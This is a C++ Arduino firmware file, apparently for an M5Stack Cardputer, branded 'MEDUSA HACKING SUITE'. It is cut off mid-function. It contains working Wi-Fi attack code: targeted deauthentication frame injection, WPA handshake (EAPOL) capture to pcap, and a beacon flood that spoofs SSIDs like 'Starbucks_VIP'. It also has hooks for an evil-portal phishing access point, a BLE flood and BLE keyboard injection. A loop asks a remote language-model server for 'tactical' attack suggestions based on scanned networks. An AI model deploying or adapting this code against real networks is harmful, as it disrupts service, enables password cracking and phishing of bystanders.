#include "common.h"
#include "esp_heap_caps.h"
#include "esp_partition.h"
#include "esp_ota_ops.h"
#include "esp_wifi.h"
#include <HTTPClient.h>
#include <AudioFileSourceSD.h>
#include <AudioGeneratorMP3.h>
#include <AudioOutput.h>
#include <ESPmDNS.h>
#include <DNSServer.h>
#include <SPI.h>
#include <Wire.h>
#include <BLEDevice.h>
#include <BLEScan.h>
#include <BLEAdvertisedDevice.h>
#include <BLEServer.h>
#include <BLEUtils.h>
#include <BLEAdvertising.h>
#include <IRrecv.h>
#include <IRsend.h>
#include <IRutils.h>
#include <WiFi.h>
#include <WebServer.h>
#include <Preferences.h>
#include <ArduinoJson.h>
#include <string>

// --- HARDWARE PIN DEFINITIONS (M5Stack Cardputer / ADV) ---
#define SD_SPI_SCK_PIN 40
#define SD_SPI_MISO_PIN 39
#define SD_SPI_MOSI_PIN 14
#define SD_SPI_CS_PIN 12
#define IR_TX_PIN 44
#define IR_RX_PIN 1
#define GROVE_SDA_PIN 2
#define GROVE_SCL_PIN 1
#define RGB_LED_PIN 21

// --- GLOBALS & PERIPHERALS REQUIRED BY BRIDGE & JOBS ---
BleKeyboard bleKeyboard("Cardputer-HID", "M5Stack", 100);
bool bleHidStarted = false;

void enableBleHid() {
    if (!bleHidStarted) {
        bleKeyboard.begin();
        bleHidStarted = true;
    }
}

bool keyExit() {
    M5Cardputer.update();
    if (M5Cardputer.Keyboard.isChange() && M5Cardputer.Keyboard.isPressed()) {
        auto status = M5Cardputer.Keyboard.keysState();
        for (auto c : status.word) {
            if (c == '`') return true;
        }
    }
    return false;
}

IRsend irsend(IR_TX_PIN);
IRrecv irrecv(IR_RX_PIN);
decode_results irResults;
uint64_t lastCapturedIrCode = 0x20DF10EF;
decode_type_t lastCapturedIrProto = NEC;

extern Preferences prefs;
extern WebServer server;
WebServer slaveServer(5001);
DNSServer dnsServer;

// --- DISPLAY & THEME ENGINE ---
int gRotation = 1, gW = 240, gH = 135;
int themeIndex = 0;
int screenBrightness = 180;
uint16_t C_BG = 0x0000, C_PRIMARY = 0x07E8, C_BRIGHT = 0x07E0, C_DARKBG = 0x0180, C_ACCENT = 0xB7E0, C_DIM = 0x02A0;
#define C_YELLOW 0xFFE0
#define C_RED 0xF800
#define C_CYAN 0x07FF

void applyTheme(int idx, bool save = true) {
    themeIndex = idx % 3;
    if (themeIndex == 0) {
        C_BG = 0x0000; C_PRIMARY = 0x07E8; C_BRIGHT = 0x07E0; C_DARKBG = 0x0180; C_ACCENT = 0xB7E0; C_DIM = 0x02A0;
    } else if (themeIndex == 1) {
        C_BG = 0x0000; C_PRIMARY = 0xFD20; C_BRIGHT = 0xFFE0; C_DARKBG = 0x3100; C_ACCENT = 0xFBE0; C_DIM = 0x4180;
    } else {
        C_BG = 0x0000; C_PRIMARY = 0xCE79; C_BRIGHT = 0xFFFF; C_DARKBG = 0x2104; C_ACCENT = 0xAD55; C_DIM = 0x4208;
    }
    if (save) prefs.putInt("theme", themeIndex);
}

void setRgbLed(uint8_t r, uint8_t g, uint8_t b) {
    neopixelWrite(RGB_LED_PIN, r, g, b);
}

void drawCyberMedusaIcon(int cx, int cy, float scale, float t) {
    uint16_t vCol = C_PRIMARY;
    uint16_t bCol = C_BRIGHT;
    uint16_t eyeCol = C_RED;

    int baseY[3] = {-14, -2, 10};
    for (int s = 0; s < 3; s++) {
        float ph = t + s * 1.2f;
        int x0 = cx - (int)(12 * scale);
        int y0 = cy + (int)(baseY[s] * scale);
        int x1 = cx - (int)((24 + sin(ph) * 4) * scale);
        int y1 = y0 - (int)((6 - cos(ph) * 4) * scale);
        int x2 = cx - (int)((35 + cos(ph * 1.3f) * 4) * scale);
        int y2 = y0 + (int)((4 + sin(ph * 1.3f) * 5) * scale);
        int hx = cx - (int)((43 + sin(ph * 1.5f) * 3) * scale);
        int hy = y2 - (int)(3 * scale);

        M5Cardputer.Display.drawLine(x0, y0, x1, y1, vCol);
        M5Cardputer.Display.drawLine(x1, y1, x2, y2, bCol);
        M5Cardputer.Display.drawLine(x2, y2, hx, hy, vCol);
        M5Cardputer.Display.fillTriangle(hx, hy - (int)(2 * scale), hx, hy + (int)(2 * scale), hx - (int)(5 * scale), hy, bCol);
    }

    for (int c = 0; c < 3; c++) {
        int y0 = cy + (int)(baseY[c] * scale);
        int x1 = cx + (int)(22 * scale);
        int x2 = cx + (int)(34 * scale);
        int y2 = y0 + (int)((c - 1) * 7 * scale);
        M5Cardputer.Display.drawLine(cx + (int)(12 * scale), y0, x1, y0, vCol);
        M5Cardputer.Display.drawLine(x1, y0, x2, y2, bCol);
        M5Cardputer.Display.drawCircle(x2 + (int)(3 * scale), y2, max(2, (int)(2.5f * scale)), bCol);
        if (((int)(t * 3) + c) % 2 == 0) {
            M5Cardputer.Display.fillCircle(x2 + (int)(3 * scale), y2, max(1, (int)(1.5f * scale)), vCol);
        }
    }

    int rx = (int)(14 * scale);
    int ry = (int)(17 * scale);
    M5Cardputer.Display.fillEllipse(cx, cy - (int)(2 * scale), rx, ry, C_DARKBG);
    M5Cardputer.Display.drawEllipse(cx, cy - (int)(2 * scale), rx, ry, bCol);
    M5Cardputer.Display.fillTriangle(cx - (int)(11 * scale), cy + (int)(5 * scale), cx + (int)(11 * scale), cy + (int)(5 * scale), cx, cy + (int)(19 * scale), C_DARKBG);
    M5Cardputer.Display.drawLine(cx - (int)(11 * scale), cy + (int)(5 * scale), cx, cy + (int)(19 * scale), bCol);
    M5Cardputer.Display.drawLine(cx + (int)(11 * scale), cy + (int)(5 * scale), cx, cy + (int)(19 * scale), vCol);
    M5Cardputer.Display.drawLine(cx, cy - ry, cx, cy + (int)(18 * scale), vCol);

    int lx = (int)(sin(t * 0.9f) * 1.5f * scale);
    M5Cardputer.Display.fillTriangle(cx - (int)(9 * scale), cy - (int)(5 * scale), cx - (int)(3 * scale), cy - (int)(3 * scale), cx - (int)(6 * scale), cy - (int)(1 * scale), eyeCol);
    M5Cardputer.Display.fillTriangle(cx + (int)(9 * scale), cy - (int)(5 * scale), cx + (int)(3 * scale), cy - (int)(3 * scale), cx + (int)(6 * scale), cy - (int)(1 * scale), eyeCol);
    M5Cardputer.Display.drawPixel(cx - (int)(6 * scale) + lx, cy - (int)(3 * scale), C_BRIGHT);
    M5Cardputer.Display.drawPixel(cx + (int)(6 * scale) + lx, cy - (int)(3 * scale), C_BRIGHT);
}

void drawMedusaBootSplash() {
    unsigned long startMs = millis();
    while (millis() - startMs < 2400) {
        float t = millis() * 0.008f;
        setRgbLed(0, ((int)(t * 4) % 2 == 0) ? 70 : 0, 0);
        M5Cardputer.Display.fillScreen(C_BG);
        drawCyberMedusaIcon(gW / 2, 38, 0.95f, t);

        M5Cardputer.Display.setTextColor(C_BRIGHT, C_BG);
        M5Cardputer.Display.setTextSize(1);
        M5Cardputer.Display.setCursor((gW - 144) / 2, 78);
        M5Cardputer.Display.print("MEDUSA HACKING SUITE");

        M5Cardputer.Display.setTextColor(C_PRIMARY, C_BG);
        M5Cardputer.Display.setTextSize(1);
        M5Cardputer.Display.setCursor((gW - 84) / 2, 94);
        M5Cardputer.Display.print("CYBER-OPS v4.0");
        delay(80);
    }
    setRgbLed(0, 0, 0);
}


// --- SYSTEM & NETWORK STATE ---
bool wifiConnected = false, sdMounted = false, isProcessing = false, slaveModeActive = true;
bool evilPortalActive = false, beaconFloodActive = false, bleFloodActive = false;
String savedSSID = "", savedPass = "", serverIP = "192.168.1.100", rpcToken = "CHANGE_ME_TOKEN";
int serverPort = 5050; // Puerto actualizado a 5050 para coincidir con ia_cli.py

// --- TARGETED HANDSHAKE & HEURISTIC SNIFFER STATE ---
bool medusaAutoMode = false;
bool targetedHsMode = false;
uint8_t targetBssid[6] = {0};
String targetHsSsid = "";
int targetHsChannel = 1;
bool targetBeaconSaved = false;
uint32_t targetEapolCount = 0;
unsigned long lastDeauthBurst = 0;

int medusaChannel = 1;
unsigned long lastChannelHop = 0, lastBeaconTick = 0, lastLedBlink = 0;
unsigned long dynamicDwellMs = 350;
uint32_t channelActivityScore[14] = {0};
bool ledBlinkState = false;
uint32_t eapolCapturedCount = 0, deauthDetectedCount = 0, networksDiscoveredCount = 0, medusaXP = 0;
int medusaLevel = 1;
String agentMood = "IDLE"; 
String aiDecisionNote = "Esperando inicio...";
File pcapFile;
bool pcapOpen = false;

enum AppState {
    ST_MAIN_MENU, ST_MODE_1_ASISTENTE, ST_MODE_2_HACKING,
    ST_MODE_3_MEDUSA, ST_MODE_4_ESCLAVO, ST_MODE_5_AJUSTES, 
    ST_WIFI_SCAN, ST_HS_TARGET_SCAN, ST_PORTAL_HTML_LIST, ST_IR_LIST, ST_RESPONSE, ST_INPUT
};
AppState st = ST_MAIN_MENU;

int mainIndex = 0, subIndex = 0, responseScrollLine = 0, activeModeContext = 0;
int wifiListIndex = 0, hsTargetIndex = 0, portalHtmlIndex = 0, irListIndex = 0;
int inputActionType = 0;
bool liveChatSession = false;
unsigned long lastUserActivityMs = 0;
bool screenAsleep = false;
int speakerVolume = 160;
unsigned long lastPorkchopAiSyncMs = 0;
String medusaBestSsid = "";
int medusaBestChannel = 1;

std::vector<String> mainModes = {
    "1. Medusa AI & Comms Link",
    "2. Medusa Tactical Ops",
    "3. Medusa Cyber Agent",
    "4. Medusa RPC Slave & Ops",
    "5. Medusa System Prefs"
};

struct ApTargetInfo {
    String ssid;
    uint8_t bssid[6];
    String bssidStr;
    int channel;
    int rssi;
};
std::vector<ApTargetInfo> hsTargets;
std::vector<String> hsTargetLabels;

std::vector<String> currentSubMenu, scannedSSIDs, scannedWifiLabels;
std::vector<String> portalHtmlFiles, irSavedLabels, irSavedRawLines;
String lastResponse, inputPrompt, inputBuffer, targetConnectSSID = "", pendingPortalSsid = "";

// --- FORWARD DECLARATIONS ---
String rpcCall(const String& method, const String& params);
void hwSetup(); 
void setupEndpoints(); 
void bridgeTick();
void drawUI();
void drawMedusaDashboard(); 
void captureAndSendVoice(int sec);
void captureAndSendVoice(int sec, bool textOnly);
void sendCommandToAssistant(String command);
void sendCommandToAssistant(String command, bool withTts);
bool downloadAndPlayMp3(String audioUrl); 
bool playMp3FromSD(const char* path); 
bool recordMicToSD(const char* path, int seconds);
String startEvilPortalWithSsid(String customSsid, String customHtml);
void stopAllRadioAttacks();

// --- HEX & IR PROTOCOL HELPERS ---
size_t hexStringToBytes(const String& hex, uint8_t* outBuf, size_t maxLen) {
    size_t count = 0;
    for (size_t i = 0; i + 1 < hex.length() && count < maxLen; i += 2) {
        while (i < hex.length() && (hex[i] == ' ' || hex[i] == ':')) i++;
        if (i + 1 >= hex.length()) break;
        char byteStr[3] = { hex[i], hex[i+1], 0 };
        outBuf[count++] = (uint8_t)strtoul(byteStr, NULL, 16);
    }
    return count;
}

decode_type_t parseIrProtocol(String protoStr) {
    protoStr.trim(); protoStr.toUpperCase();
    if (protoStr == "NEC") return NEC;
    if (protoStr == "SONY") return SONY;
    if (protoStr == "RC5") return RC5;
    if (protoStr == "RC6") return RC6;
    if (protoStr == "SAMSUNG") return SAMSUNG;
    if (protoStr == "LG") return LG;
    if (protoStr == "PANASONIC") return PANASONIC;
    if (protoStr == "JVC") return JVC;
    if (protoStr == "DENON") return DENON;
    if (protoStr == "SHARP") return SHARP;
    return NEC;
}

// --- PCAP WRITER ---
void writePcapGlobalHeader(File &f) {
    uint32_t magic = 0xa1b2c3d4, sigfigs = 0, snaplen = 65535, network = 105;
    uint16_t major = 2, minor = 4;
    int32_t thiszone = 0;
    f.write((uint8_t*)&magic, 4); f.write((uint8_t*)&major, 2); f.write((uint8_t*)&minor, 2);
    f.write((uint8_t*)&thiszone, 4); f.write((uint8_t*)&sigfigs, 4);
    f.write((uint8_t*)&snaplen, 4); f.write((uint8_t*)&network, 4);
}

void writePcapPacket(File &f, const uint8_t* buf, uint32_t len) {
    uint32_t ts_sec = millis() / 1000, ts_usec = (millis() % 1000) * 1000;
    f.write((uint8_t*)&ts_sec, 4); f.write((uint8_t*)&ts_usec, 4);
    f.write((uint8_t*)&len, 4); f.write((uint8_t*)&len, 4);
    f.write(buf, len);
    f.flush();
}

// --- PROMISCUOUS 802.11 SNIFFER (TARGETED + AUTONOMOUS) ---
void IRAM_ATTR wifiSnifferCallback(void* buf, wifi_promiscuous_pkt_type_t type) {
    if (type != WIFI_PKT_DATA && type != WIFI_PKT_MGMT) return;
    const wifi_promiscuous_pkt_t *ppkt = (wifi_promiscuous_pkt_t *)buf;
    const uint8_t *payload = ppkt->payload;
    uint32_t len = ppkt->rx_ctrl.sig_len;
    int ch = ppkt->rx_ctrl.channel;
    if (len < 28 || ch < 1 || ch > 13) return;

    if (targetedHsMode) {
        if (type == WIFI_PKT_MGMT && payload[0] == 0x80 && !targetBeaconSaved) {
            if (memcmp(&payload[16], targetBssid, 6) == 0) {
                if (pcapOpen && pcapFile) {
                    writePcapPacket(pcapFile, payload, len);
                    targetBeaconSaved = true;
                }
            }
        }
        if (type == WIFI_PKT_DATA) {
            bool matchAp = (memcmp(&payload[4], targetBssid, 6) == 0) ||
                           (memcmp(&payload[10], targetBssid, 6) == 0) ||
                           (memcmp(&payload[16], targetBssid, 6) == 0);
            if (matchAp) {
                for (uint32_t i = 24; i < len - 4; i++) {
                    if (payload[i] == 0x88 && payload[i+1] == 0x8E) {
                        targetEapolCount++;
                        eapolCapturedCount++;
                        agentMood = "EXCITADO";
                        if (pcapOpen && pcapFile) writePcapPacket(pcapFile, payload, len);
                        break;
                    }
                }
            }
        }
        return;
    }

    channelActivityScore[ch]++;

    if (type == WIFI_PKT_MGMT) {
        if (payload[0] == 0x80) {
            networksDiscoveredCount++;
            if (pcapOpen && pcapFile && (networksDiscoveredCount % 5 == 0)) writePcapPacket(pcapFile, payload, len);
        }
        if (payload[0] == 0xC0 || payload[0] == 0xA0) {
            deauthDetectedCount++;
            channelActivityScore[ch] += 25;
            agentMood = "ALERTA";
            aiDecisionNote = "Deauth en CH" + String(ch) + " -> Fijando";
        }
    }

    if (type == WIFI_PKT_DATA) {
        channelActivityScore[ch] += 2;
        for (uint32_t i = 24; i < len - 4; i++) {
            if (payload[i] == 0x88 && payload[i+1] == 0x8E) {
                eapolCapturedCount++;
                medusaXP += 35;
                medusaLevel = 1 + (medusaXP / 100);
                channelActivityScore[ch] += 50;
                agentMood = "EXCITADO";
                aiDecisionNote = "EAPOL en CH" + String(ch) + " guardado!";
                if (pcapOpen && pcapFile) writePcapPacket(pcapFile, payload, len);
                break;
            }
        }
    }
}

void sendTargetedDeauthFrame(const uint8_t* bssid) {
    uint8_t deauthPkt[26] = {
        0xC0, 0x00, 0x3A, 0x01,
        0xFF, 0xFF, 0xFF, 0xFF, 0xFF, 0xFF,
        0x00, 0x00, 0x00, 0x00, 0x00, 0x00,
        0x00, 0x00, 0x00, 0x00, 0x00, 0x00,
        0x00, 0x00, 0x07, 0x00
    };
    memcpy(&deauthPkt[10], bssid, 6);
    memcpy(&deauthPkt[16], bssid, 6);
    esp_wifi_80211_tx(WIFI_IF_AP, deauthPkt, sizeof(deauthPkt), false);
    
    deauthPkt[0] = 0xA0;
    esp_wifi_80211_tx(WIFI_IF_AP, deauthPkt, sizeof(deauthPkt), false);
}

void startTargetedHandshakeCapture(const ApTargetInfo& target) {
    stopAllRadioAttacks();
    WiFi.disconnect(true);
    wifiConnected = false;
    WiFi.mode(WIFI_AP_STA);
    WiFi.softAP("HiddenNode", "12345678", target.channel, 1);
    delay(80);

    memcpy(targetBssid, target.bssid, 6);
    targetHsSsid = target.ssid;
    targetHsChannel = target.channel;
    targetBeaconSaved = false;
    targetEapolCount = 0;

    if (sdMounted) {
        if (!SD.exists("/captures")) SD.mkdir("/captures");
        String cleanSsid = target.ssid;
        cleanSsid.replace(" ", "_"); cleanSsid.replace("/", "_");
        if (!cleanSsid.length()) cleanSsid = "hidden";
        String fname = "/captures/hs_" + cleanSsid + "_" + String(millis()) + ".pcap";
        pcapFile = SD.open(fname.c_str(), FILE_WRITE);
        if (pcapFile) { writePcapGlobalHeader(pcapFile); pcapOpen = true; }
    }

    esp_wifi_set_channel(targetHsChannel, WIFI_SECOND_CHAN_NONE);
    esp_wifi_set_promiscuous(true);
    esp_wifi_set_promiscuous_rx_cb(&wifiSnifferCallback);
    targetedHsMode = true;
    agentMood = "CAZA";
}

void stopTargetedHandshakeCapture() {
    if (!targetedHsMode) return;
    esp_wifi_set_promiscuous(false);
    WiFi.softAPdisconnect(true);
    if (pcapOpen && pcapFile) { pcapFile.close(); pcapOpen = false; }
    targetedHsMode = false;
    agentMood = "IDLE";
    setRgbLed(0, 0, 0);
}

void startMedusaEngine() {
    if (medusaAutoMode) return;
    stopAllRadioAttacks();
    WiFi.disconnect(true);
    wifiConnected = false;
    WiFi.mode(WIFI_STA);
    
    if (sdMounted) {
        if (!SD.exists("/captures")) SD.mkdir("/captures");
        String fname = "/captures/porkchop_" + String(millis()) + ".pcap";
        pcapFile = SD.open(fname.c_str(), FILE_WRITE);
        if (pcapFile) { writePcapGlobalHeader(pcapFile); pcapOpen = true; }
    }
    esp_wifi_set_promiscuous(true);
    esp_wifi_set_promiscuous_rx_cb(&wifiSnifferCallback);
    medusaAutoMode = true;
    agentMood = "CAZA";
    aiDecisionNote = "Escaneo adaptativo activo";
}

void reconnectSavedWifiQuick() {
    if (!savedSSID.length()) return;
    WiFi.mode(WIFI_STA);
    WiFi.begin(savedSSID.c_str(), savedPass.c_str());
    unsigned long t = millis();
    while (WiFi.status() != WL_CONNECTED && millis() - t < 6000) delay(150);
    wifiConnected = (WiFi.status() == WL_CONNECTED);
    if (wifiConnected) { MDNS.begin("cardputer"); MDNS.addService("http", "tcp", 5001); }
}

void stopMedusaEngine() {
    if (!medusaAutoMode) return;
    esp_wifi_set_promiscuous(false);
    if (pcapOpen && pcapFile) { pcapFile.close(); pcapOpen = false; }
    medusaAutoMode = false;
    agentMood = "IDLE";
    aiDecisionNote = "Motor detenido";
    setRgbLed(0, 0, 0);
    reconnectSavedWifiQuick();
}

void runMedusaAiCycle() {
    esp_wifi_set_promiscuous(false);
    isProcessing = true;
    aiDecisionNote = "Escaneando espectro RF...";
    drawMedusaDashboard();

    int n = WiFi.scanNetworks(false, true);
    String scanSummary = "";
    int bestRssi = -999;
    medusaBestSsid = "";
    medusaBestChannel = 1;
    for (int i = 0; i < n && i < 8; i++) {
        String s = WiFi.SSID(i).length() ? WiFi.SSID(i) : "<Oculta>";
        int rssi = WiFi.RSSI(i);
        int ch = WiFi.channel(i);
        if (WiFi.SSID(i).length() && rssi > bestRssi) {
            bestRssi = rssi;
            medusaBestSsid = WiFi.SSID(i);
            medusaBestChannel = ch;
        }
        scanSummary += s + "(ch" + String(ch) + "," + String(rssi) + "dB); ";
    }
    WiFi.scanDelete();

    aiDecisionNote = "Consultando cerebro ia_cli...";
    drawMedusaDashboard();
    reconnectSavedWifiQuick();

    if (wifiConnected) {
        WiFiClient client; HTTPClient http;
        http.begin(client, "http://" + serverIP + ":" + String(serverPort) + "/command");
        http.setTimeout(35000);
        http.addHeader("Content-Type", "application/json");
        String prompt = "[MEDUSA CYBER AGENT] Entorno RF detectado: " + scanSummary +
                        " | EAPOL capturados: " + String(eapolCapturedCount) +
                        " | Mejor objetivo: " + (medusaBestSsid.length() ? medusaBestSsid : "Ninguno") +
                        ". Analiza brevemente los objetivos y sugiere accion tactica (nativa Cardputer o remota en Mac).";
        JsonDocument req; req["cmd"] = prompt; req["tts"] = false;
        String payload; serializeJson(req, payload);
        int codeHttp = http.POST(payload);
        if (codeHttp == 200) {
            JsonDocument res;
            if (!deserializeJson(res, http.getString())) {
                String iaAdvice = res["response"].as<String>();
                medusaAutoMode = false;
                agentMood = "ALERTA";
                isProcessing = false;
                setRgbLed(0, 0, 0);
                setOut("[MEDUSA AGENT + STATION]\n" + iaAdvice +
                       "\n------------------------\n"
                       "[1] Capturar Handshake (" + (medusaBestSsid.length() ? medusaBestSsid : "Scan") + ")\n"
                       "[2] Nmap Red Local en Mac\n"
                       "[3] Seguir Patrulla RF\n"
                       "[`] Salir a Menu Normal");
                return;
            }
        }
        http.end();
    }

    isProcessing = false;
    WiFi.disconnect(true);
    wifiConnected = false;
    WiFi.mode(WIFI_STA);
    esp_wifi_set_promiscuous(true);
    esp_wifi_set_promiscuous_rx_cb(&wifiSnifferCallback);
    aiDecisionNote = "Patrulla RF local activa";
    lastPorkchopAiSyncMs = millis();
}

void stopAllRadioAttacks() {
    stopMedusaEngine();
    stopTargetedHandshakeCapture();
    if (beaconFloodActive) { beaconFloodActive = false; WiFi.softAPdisconnect(true); }
    if (evilPortalActive) { evilPortalActive = false; dnsServer.stop(); WiFi.softAPdisconnect(true); }
    agentMood = "IDLE";
    setRgbLed(0, 0, 0);
}

// --- RAW 802.11 BEACON INJECTION ---
uint8_t beaconPacket[109] = {
    0x80, 0x00, 0x00, 0x00, 0xff, 0xff, 0xff, 0xff, 0xff, 0xff,
    0xde, 0xad, 0xbe, 0xef, 0x00, 0x01, 0xde, 0xad, 0xbe, 0xef, 0x00, 0x01,
    0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00,
    0x64, 0x00, 0x31, 0x04, 0x00, 0x0c
};

void sendRandomBeacon() {
    const char* ssids[] = {"Free_WiFi_5G", "Starbucks_VIP", "iPhone_15_Pro", "TP-Link_Ext", "Megacable_2.4G", "Cyber_Node_01"};
    const char* chosen = ssids[random(0, 6)];
    uint8_t pkt[128];
    memcpy(pkt, beaconPacket, 38);
    uint8_t slen = strlen(chosen);
    pkt[37] = slen;
    for (int i = 0; i < 6; i++) { pkt[10+i] = random(0, 255); pkt[16+i] = pkt[10+i]; }
    memcpy(&pkt[38], chosen, slen);
    uint8_t rates[] = {0x01, 0x08, 0x82, 0x84, 0x8b, 0x96, 0x24, 0x30, 0x48, 0x6c, 0x03, 0x01, (uint8_t)medusaChannel};
    memcpy(&pkt[38 + slen], rates, sizeof(rates));
    esp_wifi_80211_tx(WIFI_IF_AP, pkt, 38 + slen + sizeof(rates), false);
}

// --- SMART POWER-SAVING LED CONTROLLER ---
void updateAgentLedAndMood() {
    bool isWorking = isProcessing || medusaAutoMode || targetedHsMode || evilPortalActive || beaconFloodActive || bleFloodActive;
    if (!isWorking) {
        setRgbLed(0, 0, 0);
        return;
    }
    if (millis() - lastLedBlink < 280) return;
    lastLedBlink = millis();
    ledBlinkState = !ledBlinkState;
    setRgbLed(0, ledBlinkState ? 65 : 0, 0);
}

// --- HELPER FUNCTIONS ---
int maxCharsForWidth() { int m = (gW - 8) / 6; return m < 8 ? 8 : m; }
String trunc(const String& s, int mc) { return ((int)s.length() > mc) ? s.substring(0, mc) : s; }
void setOut(String t) { lastResponse = t; responseScrollLine = 0; st = ST_RESPONSE; drawUI(); }

void applyRotation(int r, bool save = true) {
    r = ((r % 4) + 4) % 4; gRotation = r;
    M5Cardputer.Display.setRotation(r);
    gW = M5Cardputer.Display.width(); gH = M5Cardputer.Display.height();
    if (save) prefs.putInt("rotation", r);
}

void autoOrient() {
    int savedRot = prefs.getInt("rotation", 1);
    if (savedRot != 1 && savedRot != 3) savedRot = 1;
    applyRotation(savedRot, true);
    if (gW < gH) applyRotation(1, true);
}

String getMoodFace() {
    if (agentMood == "EXCITADO") return "(^O^)";
    if (agentMood == "CAZA") return "(o_O)";
    if (agentMood == "ALERTA") return "(-.-)";
    return "(-_-)";
}

// --- AUDIO & ASSISTANT BRIDGE FUNCTIONS ---
bool playMp3FromSD(const char* path) {
    if (!sdMounted || !SD.exists(path)) return false;
    M5Cardputer.Speaker.setVolume(200);
    AudioFileSourceSD* file = new AudioFileSourceSD(path);
    class AudioOutputM5Speaker : public AudioOutput {
    public:
        AudioOutputM5Speaker() { hertz = 16000; memset(buf, 0, sizeof(buf)); }
        virtual bool begin() override { return true; }
        virtual bool SetRate(int hz) override { hertz = hz; return true; }
        virtual bool ConsumeSample(int16_t sample[2]) override {
            buf[idx++] = (sample[0] + sample[1]) / 2;
            if (idx >= 256) { M5Cardputer.Speaker.playRaw(buf, 256, hertz, false); while (M5Cardputer.Speaker.isPlaying()) delay(1); idx = 0; }
            return true;
        }
        virtual bool stop() override { if (idx > 0) { M5Cardputer.Speaker.playRaw(buf, idx, hertz, false); idx = 0; } return true; }
    private:
        int16_t buf[256]; size_t idx = 0;
    };
    AudioOutputM5Speaker* out = new AudioOutputM5Speaker();
    AudioGeneratorMP3* mp3 = new AudioGeneratorMP3();
    if (!mp3->begin(file, out)) { delete mp3; delete out; delete file; return false; }
    while (mp3->isRunning()) { if (!mp3->loop()) mp3->stop(); }
    delete mp3; delete out; delete file; return true;
}

bool recordMicToSD(const char* path, int seconds) {
    if (!sdMounted) return false;
    seconds = constrain(seconds, 1, 15);
    const uint32_t sr = 16000, total = sr * seconds;
    int16_t* buf = (int16_t*)malloc(512 * sizeof(int16_t));
    if (!buf) return false;
    if (SD.exists(path)) SD.remove(path);
    File f = SD.open(path, FILE_WRITE);
    if (!f) { free(buf); return false; }
    struct WavHeader {
        char riff[4] = {'R','I','F','F'}; uint32_t fileSize; char wave[4] = {'W','A','V','E'};
        char fmt[4] = {'f','m','t',' '}; uint32_t fmtSize = 16; uint16_t audioFormat = 1;
        uint16_t numChannels = 1; uint32_t sampleRate = 16000; uint32_t byteRate = 32000;
        uint16_t blockAlign = 2; uint16_t bitsPerSample = 16; char data[4] = {'d','a','t','a'}; uint32_t dataSize;
    } h;
    h.dataSize = total * 2; h.fileSize = h.dataSize + sizeof(WavHeader) - 8;
    f.write((uint8_t*)&h, sizeof(WavHeader));
    M5Cardputer.Speaker.end(); M5Cardputer.Mic.begin();
    uint32_t rec = 0;
    while (rec < total) {
        size_t n = min((uint32_t)512, total - rec);
        if (M5Cardputer.Mic.record(buf, n, sr)) { f.write((uint8_t*)buf, n * 2); rec += n; }
    }
    M5Cardputer.Mic.end(); M5Cardputer.Speaker.begin(); f.close(); free(buf);
    return true;
}

bool downloadAndPlayMp3(String audioUrl) {
    if (!sdMounted || !wifiConnected || !audioUrl.length()) return false;
    WiFiClient client; HTTPClient http; http.begin(client, audioUrl);
    if (http.GET() == 200) {
        if (SD.exists("/tts.mp3")) SD.remove("/tts.mp3");
        File outMp3 = SD.open("/tts.mp3", FILE_WRITE);
        if (outMp3) { http.writeToStream(&outMp3); outMp3.close(); http.end(); return playMp3FromSD("/tts.mp3"); }
    }
    http.end(); return false;
}

void captureAndSendVoice(int sec) { captureAndSendVoice(sec, false); }

void captureAndSendVoice(int sec, bool textOnly) {
    if (!wifiConnected || !sdMounted) { setOut("Requiere Wi-Fi y microSD."); return; }
    isProcessing = true; setRgbLed(50, 0, 0); setOut("Grabando voz (" + String(sec) + "s)...");
    M5Cardputer.Speaker.tone(1500, 100); delay(120);
    if (!recordMicToSD("/rec.wav", sec)) { setOut("Error en grabacion."); isProcessing = false; setRgbLed(0,0,0); return; }
    M5Cardputer.Speaker.tone(900, 100); setOut("Enviando a ia_cli / 9Router...");
    File f = SD.open("/rec.wav", FILE_READ);
    WiFiClient client; HTTPClient http;
    String vUrl = "http://" + serverIP + ":" + String(serverPort) + "/voice" + (textOnly ? "?text_only=1" : "");
    http.begin(client, vUrl);
    http.setTimeout(60000);
    client.setTimeout(60); http.addHeader("Content-Type", "audio/wav");
    int httpCode = http.sendRequest("POST", &f, f.size()); f.close();
    if (httpCode > 0) {
        String response = http.getString(); JsonDocument resDoc;
        if (!deserializeJson(resDoc, response)) {
            setOut(resDoc["response"].is<const char*>() ? resDoc["response"].as<String>() : response);
            if (!textOnly && resDoc["mp3_url"].is<const char*>()) downloadAndPlayMp3(resDoc["mp3_url"].as<String>());
        } else setOut(response);
    } else setOut("Error HTTP /voice: " + String(httpCode));
    http.end(); isProcessing = false; setRgbLed(0, 0, 0);
}

void sendCommandToAssistant(String command) { sendCommandToAssistant(command, true); }

void sendCommandToAssistant(String command, bool withTts) {
    if (!wifiConnected) {
        Serial.println("{\"event\":\"cardputer_cmd\",\"cmd\":\"" + command + "\"}");
        setOut("USB Serial CMD:\n" + command);
        return;
    }
    isProcessing = true; setRgbLed(50, 0, 0);
    setOut((withTts ? "[VOZ/IA] " : "[CHAT LIVE] ") + String("Procesando en ia_cli...\n> ") + command);
    WiFiClient client; HTTPClient http;
    http.begin(client, "http://" + serverIP + ":" + String(serverPort) + "/command");
    http.setTimeout(60000);
    client.setTimeout(60); http.addHeader("Content-Type", "application/json");
    JsonDocument reqDoc; reqDoc["cmd"] = command; reqDoc["device_ip"] = WiFi.localIP().toString(); reqDoc["tts"] = withTts;
    String payload; serializeJson(reqDoc, payload);
    int httpCode = http.POST(payload);
    if (httpCode > 0) {
        String response = http.getString(); JsonDocument resDoc;
        if (!deserializeJson(resDoc, response)) {
            String replyTxt = resDoc["response"].is<const char*>() ? resDoc["response"].as<String>() : response;
            if (liveChatSession) {
                replyTxt = "[ia_cli RESPUESTA] (Enter=Responder | `=Salir)\n----------------------------------------\n" + replyTxt;
            }
            setOut(replyTxt);
            if (withTts && resDoc["mp3_url"].is<const char*>()) downloadAndPlayMp3(resDoc["mp3_url"].as<String>());
        } else setOut(response);
    } else setOut("Error HTTP (" + String(httpCode) + ")");
    http.end(); isProcessing = false; setRgbLed(0, 0, 0);
}

// --- UI DRAWING FUNCTIONS ---
void drawStatusbar() {
    M5Cardputer.Display.fillRect(0, 0, gW, 18, C_DARKBG);
    M5Cardputer.Display.drawLine(0, 17, gW, 17, C_DIM);

    int bat = M5Cardputer.Power.getBatteryLevel();
    int cpu = getCpuFrequencyMhz();
    String sdTag = sdMounted ? "SD" : "NO-SD";

    uint16_t statusCol = C_PRIMARY;
    String netTag = "";
    if (targetedHsMode) {
        statusCol = C_RED;
